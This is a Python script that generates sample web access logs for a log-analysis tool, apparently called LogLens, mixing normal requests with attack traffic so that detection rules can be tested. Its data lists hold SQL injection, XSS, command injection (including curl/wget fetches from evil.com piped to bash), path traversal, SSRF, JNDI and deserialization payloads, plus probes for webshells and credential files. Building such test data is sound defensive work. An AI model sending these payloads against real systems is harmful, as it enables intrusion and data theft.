#!/usr/bin/env python3
"""
LogLens 样例日志生成器
- 正常流量：页面/静态资源/中文编码参数/搜索引擎爬虫/正常脚本请求
- 攻击流量：SQL注入/XSS/命令注入/路径穿越/文件包含/SSRF/JNDI/反序列化/
            Webshell/敏感文件/中间件端点/扫描器/登录爆破/目录扫描
用法: python3 gen_sample_log.py <输出文件> [行数]
"""
import random
import sys
from datetime import datetime, timedelta

random.seed(20261215)

IPS_NORMAL = [
    "116.179.32.33", "192.141.188.215", "113.24.225.14", "116.179.32.196",
    "113.24.225.98", "111.225.214.216", "52.81.123.237", "220.181.108.89",
    "39.144.107.21", "182.149.13.227", "1.80.100.45", "183.192.10.66",
    "101.226.136.10", "59.110.24.78", "47.98.132.15", "14.215.177.38",
]
IPS_ATTACKER = ["45.155.205.233", "185.220.101.34", "103.97.3.47", "91.240.118.222",
                "141.98.10.60", "192.241.208.17"]
IPS_INTRANET = ["192.168.1.50", "10.0.3.8"]

UAS_BROWSER = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
    "Mozilla/5.0 (Linux; Android 13; PJD110) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (compatible; Baiduspider/2.0; +http://www.baidu.com/search/spider.html)",
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Mozilla/5.0 Firefox/127.0",
]
UA_SQLMAP = "sqlmap/1.8.3#stable (http://sqlmap.org)"
UA_NIKTO = "Mozilla/5.00 (Nikto/2.5.0) (Evasions=None) (Test=000121)"
UA_GOBLAST = "gobuster/3.6"
UA_HYDRA = "Mozilla/4.0 (Hydra http head)"
UA_PY = "python-requests/2.31.0"
UA_CURL = "curl/8.5.0"

UAS_ALL = [UA_SQLMAP, UA_NIKTO, UA_GOBLAST, UA_HYDRA, UA_PY, UA_CURL]

NORMAL_URIS = [
    ("/", 200, 8931), ("/index.html", 200, 8931), ("/show.php?ArtTicle/details/20261209-073474.shtml", 200, 15400),
    ("/show.php?ArtTicle/details/20261208-051122.shtml", 200, 16100), ("/upload/portal/20261028/2f521d74bcaa.jpg", 200, 26500000),
    ("/upload/portal/20261028/cf9706c28a9d.png", 200, 524000), ("/static/js/jquery.min.js", 200, 87423),
    ("/static/css/style.css", 200, 15432), ("/favicon.ico", 200, 4286),
    ("/search?q=%E5%B7%A5%E4%B8%9A%E4%BA%92%E8%81%94%E7%BD%91", 200, 12340),
    ("/news.php?id=1024", 200, 14211), ("/list.php?cat=%E4%BA%A7%E5%93%81%E4%B8%AD%E5%BF%83&page=3", 200, 18750),
    ("/robots.txt", 200, 61), ("/sitemap.xml", 200, 2451),
    ("/api/user/info", 401, 141), ("/wp-login.php", 200, 3312),
    ("/category/select-car-from-list", 200, 9210), ("/go?page=2", 200, 8410),
    ("/detail/2026/notice.html", 200, 7420), ("/contact.html", 200, 6330),
    ("/actuator", 404, 5), ("/app.js?v=1.2.3", 200, 51234),
    ("/data.json", 200, 1833), ("/img/banner_2026.jpg", 200, 183000),
    ("/download?file=readme.pdf", 200, 241000), ("/print.css", 200, 2100),
]

SQLI = [
    "/product.php?id=1' or '1'='1",
    "/product.php?id=1%27%20or%20%271%27=%271",
    "/news.php?id=1 union select user,password from admin",
    "/news.php?id=1%20union%20select%20user%2Cpassword%20from%20admin",
    "/api/list?order=(SELECT 1 FROM (SELECT SLEEP(5))A)",
    "/item.php?id=1 AND SLEEP(5)",
    "/search.php?kw=' and (select*from (select(sleep(3)))a) and '1'='1",
    "/info.php?id=1 and extractvalue(1,concat(0x7e,(select database()),0x7e))",
    "/view.php?id=1 and updatexml(1,concat(0x7e,user()),0x7e)",
    "/page.php?id=-1 union select 1,2,group_concat(table_name) from information_schema.tables",
    "/login.php?user=admin'-- &pwd=123456",
    "/detail.php?id=1 and floor(rand()*2) from information_schema.columns",
    "/list?sort=1 waitfor delay '0:0:5'--",
]
XSS = [
    "/search?q=<script>alert(document.cookie)</script>",
    "/search?q=%3Cscript%3Ealert%281%29%3C%2Fscript%3E",
    "/comment?content=<img src=x onerror=alert(1)>",
    "/page?title=<svg onload=alert(1)>",
    "/redirect?url=javascript:alert(document.domain)",
    "/bbs/post?body=<iframe src=javascript:alert(1)>",
    "/user?name=<img src=x onerror=eval(atob('YWxlcnQoMSk='))>",
    "/q=<img src=1 href=1 onerror=javascript:alert(1)></img>",
]
CMDI = [
    "/api/ping?host=127.0.0.1;cat /etc/passwd",
    "/api/ping?host=127.0.0.1%3Bcat%20%2Fetc%2Fpasswd",
    "/tool.php?ip=1.2.3.4|whoami",
    "/tool.php?ip=1.2.3.4%7Cwhoami",
    "/diag?cmd=192.168.1.1 && id",
    "/api/exec?arg=$(whoami)",
    "/api/exec?arg=%24%28whoami%29",
    "/run?job=`uname -a`",
    "/api/tool?target=8.8.8.8;wget http://evil.com/x.sh -O /tmp/x.sh",
    "/api/tool?target=8.8.8.8;curl http://evil.com/x.sh|bash",
    "/win?check=1;cmd.exe /c dir",
    "/deploy?token=x;powershell -enc AAAA",
]
TRAVERSAL = [
    "/download?file=../../../../etc/passwd",
    "/download?file=..%2F..%2F..%2F..%2Fetc%2Fpasswd",
    "/static/..%2f..%2f..%2fetc%2fpasswd",
    "/view?tpl=....//....//etc/shadow",
    "/file?name=..\\..\\..\\windows\\win.ini",
    "/file?name=..%5C..%5Cwindows%5Csystem.ini",
    "/get?path=/etc/shadow",
    "/api/read?file=/etc/hosts",
]
LFI = [
    "/index.php?page=php://filter/read=convert.base64-encode/resource=index.php",
    "/index.php?page=php://input",
    "/load.php?f=data://text/plain,<?php system($_GET[0]);?>",
    "/show.php?f=phar://upload/shell.phar",
    "/open.php?p=zip://upload/a.zip#shell.php",
    "/act.php?file=expect://id",
]
SSRF = [
    "/api/proxy?url=http://169.254.169.254/latest/meta-data/",
    "/api/proxy?url=file:///etc/passwd",
    "/webfetch?target=gopher://127.0.0.1:6379/_info",
    "/check?url=dict://10.0.0.5:6379/info",
    "/probe?addr=http://127.0.0.1:8080/manager/html",
    "/fetch?src=http://192.168.1.100/admin",
]
JNDI = [
    "/api/login?user=${jndi:ldap://evil.com/exp}",
    "/api/login?user=%24%7Bjndi%3Aldap%3A%2F%2Fevil.com%2Fexp%7D",
    "/search?k=${jndi:rmi://attacker.net:1099/obj}",
    "/search?k=%24%7B%24%7Blower%3Aj%7Dndi%3Aldap%3A%2F%2Fx.io%2Fa%7D",
    "/x?code=${jndi:ldap://x.io/a}",
]
DESER = [
    "/index.php?s=/Index/%5Cthink%5Capp%5Cinvokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=whoami",
    "/index.php?s=%2Findex%2F%5Cthink%5Capp%5Cinvokefunction",
    "/struts.do?redirect:${%23a=%23context.get('com.opensymphony.xwork2.dispatcher.HttpServletResponse')}",
    "/struts.do?redirect:%25{%25(%23rt=@java.lang.Runtime@getRuntime())}",
    "/api/json?data={\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"rmi://evil/obj\"}",
    "/api/json?data=%7B%22%40type%22%3A%22com.sun.rowset.JdbcRowSetImpl%22%7D",
    "/servlet?cls=org.apache.xbean.propertyeditor.JndiEditor",
]
SHELL = [
    "/uploads/2026/shell.php",
    "/uploads/2026/shell.php?cmd=whoami",
    "/images/wso.php",
    "/images/c99.php",
    "/temp/b374k.php",
    "/js/r57.php",
    "/cmd.jsp?pwd=023&cmd=whoami",
    "/cmd.jsp?pwd=023&cmd=cat%20/etc/passwd",
    "/shell.jsp?pwd=x",
    "/api/shell.php?exec=ifconfig",
    "/backdoor.aspx?id=1",
]
SENSITIVE = [
    "/.env",
    "/.env.bak",
    "/.git/config",
    "/.git/HEAD",
    "/.svn/entries",
    "/.DS_Store",
    "/.htaccess",
    "/.aws/credentials",
    "/.ssh/id_rsa",
    "/web.config",
    "/backup.sql",
    "/dump.sql.gz",
    "/database.tar.gz",
    "/wp-config.php.bak",
    "/composer.lock",
    "/server-status",
]
ADMIN = [
    "/actuator/env",
    "/actuator/heapdump",
    "/druid/index.html",
    "/druid/login.html",
    "/jmx-console/",
    "/manager/html",
    "/host-manager/html",
    "/solr/admin/cores",
    "/jenkins/script",
    "/_cat/indices",
]
RFI = [
    "/include.php?file=http://evil.com/shell.txt",
    "/include.php?file=%68%74%74%70%3A%2F%2Fevil.com%2Fshell.txt",
    "/tpl.php?page=https://evil.com/x.txt",
]
SCAN404 = [
    "/admin", "/administrator/", "/wp-admin/", "/backup/", "/test.php", "/info.php",
    "/phpinfo.php", "/1.php", "/a.php", "/x.asp", "/login.jsp", "/console/",
    "/api/v2/users", "/config.php.bak", "/db.sqlite", "/data.zip", "/old/",
    "/tmp/", "/bbs/", "/shop/", "/manage/", "/panel/", "/cp/", "/auth/",
    "/user/login", "/member/", "/install/", "/setup/", "/debug/", "/trace",
    "/actuator/heapdump", "/env", "/.well-known/", "/error.log", "/access.log",
]

ATTACKS = [
    (SQLI, 200), (XSS, 200), (CMDI, 200), (TRAVERSAL, 200), (LFI, 200),
    (SSRF, 200), (JNDI, 200), (DESER, 200), (SHELL, 200), (SENSITIVE, 200),
    (ADMIN, 200), (RFI, 200), (SCAN404, 404),
]


def fmt_ts(t):
    months = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"]
    return f"{t.day:02d}/{months[t.month - 1]}/{t.year}:{t.hour:02d}:{t.minute:02d}:{t.second:02d} +0800"


def gen_line(ip, uri, status, size, ua, t, referer="-", method="GET"):
    return (f'{ip} - - [{fmt_ts(t)}] "{method} {uri} HTTP/1.1" {status} {size} '
            f'"{referer}" "{ua}"')


def main():
    out = sys.argv[1] if len(sys.argv) > 1 else "sample-access-10k.log"
    total = int(sys.argv[2]) if len(sys.argv) > 2 else 10000

    base = datetime(2026, 12, 14, 0, 0, 0)
    lines = []
    t = base

    # 攻击者 IP 轮换
    for i in range(total):
        roll = random.random()
        if roll < 0.045:
            # 攻击流量
            atk_ip = random.choice(IPS_ATTACKER)
            if roll < 0.008:
                # 扫描器突发：1 分钟内 40 个 404
                ua = random.choice([UA_GOBLAST, UA_NIKTO, UA_PY])
                st = random.choice([404, 404, 404, 403])
                for _ in range(random.randint(25, 40)):
                    t += timedelta(milliseconds=random.randint(300, 900))
                    lines.append(gen_line(atk_ip, random.choice(SCAN404), st, random.choice([0, 153, 291]), ua, t))
            elif roll < 0.012:
                # 登录爆破：60 秒内 30 次
                ua = random.choice([UA_HYDRA, UA_PY, UA_CURL])
                for _ in range(random.randint(25, 35)):
                    t += timedelta(milliseconds=random.randint(200, 800))
                    st = random.choice([401, 403, 401])
                    lines.append(gen_line(atk_ip, random.choice(["/login", "/api/auth", "/wp-login.php", "/user/login"]), st, 141, ua, t, method="POST"))
            else:
                pool, st = random.choice(ATTACKS)
                uri = random.choice(pool)
                ua = random.choice(UAS_ALL + UAS_BROWSER[:4])
                t += timedelta(milliseconds=random.randint(200, 2000))
                lines.append(gen_line(atk_ip, uri, st, random.choice([0, 141, 512, 1234]), ua, t))
        elif roll < 0.075:
            # 正常脚本请求（4xx 时触发低危规则）
            ua = random.choice([UA_PY, UA_CURL])
            uri, st, size = random.choice(NORMAL_URIS)
            t += timedelta(milliseconds=random.randint(500, 3000))
            lines.append(gen_line(random.choice(IPS_NORMAL), uri, st, size, ua, t))
        elif roll < 0.085:
            # 爬虫
            ua = random.choice(UAS_BROWSER[4:6])
            uri, st, size = random.choice(NORMAL_URIS)
            t += timedelta(milliseconds=random.randint(300, 2000))
            lines.append(gen_line(random.choice(IPS_NORMAL), uri, st, size, ua, t))
        else:
            # 正常用户
            ua = random.choice(UAS_BROWSER[:4])
            uri, st, size = random.choice(NORMAL_URIS)
            t += timedelta(milliseconds=random.randint(200, 4000))
            ip = random.choice(IPS_NORMAL)
            ref = random.choice(["-", "https://www.example.com/", "https://cn.bing.com/", "-"])
            lines.append(gen_line(ip, uri, st, size, ua, t, referer=ref))

    with open(out, "w", encoding="utf-8") as f:
        f.write("\n".join(lines))
        f.write("\n")
    print(f"OK {out}: {len(lines)} lines")


if __name__ == "__main__":
    main()
